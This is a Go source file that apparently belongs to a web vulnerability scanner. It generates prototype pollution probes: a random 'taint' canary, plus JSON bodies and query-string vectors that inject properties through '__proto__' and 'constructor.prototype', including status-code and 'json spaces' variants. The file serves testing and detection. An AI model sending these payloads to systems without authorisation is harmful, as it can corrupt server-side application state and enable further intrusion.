package payload

import (
	"crypto/rand"
	"encoding/hex"
	"strconv"
)

func Canary() string {
	buffer := make([]byte, 4)
	if _, err := rand.Read(buffer); err != nil {
		return "taint0000"
	}
	return "taint" + hex.EncodeToString(buffer)
}

func ReflectBodies(property, value string) []string {
	return []string{
		`{"__proto__":{"` + property + `":"` + value + `"}}`,
		`{"constructor":{"prototype":{"` + property + `":"` + value + `"}}}`,
	}
}

func StatusBodies(code int) []string {
	status := strconv.Itoa(code)
	return []string{
		`{"__proto__":{"status":` + status + `}}`,
		`{"constructor":{"prototype":{"status":` + status + `}}}`,
	}
}

func SpacesBodies() []string {
	return []string{
		`{"__proto__":{"json spaces":10}}`,
		`{"constructor":{"prototype":{"json spaces":10}}}`,
	}
}

func QueryVectors(property, value string) []string {
	return []string{
		"__proto__[" + property + "]=" + value,
		"constructor[prototype][" + property + "]=" + value,
		"__proto__." + property + "=" + value,
	}
}
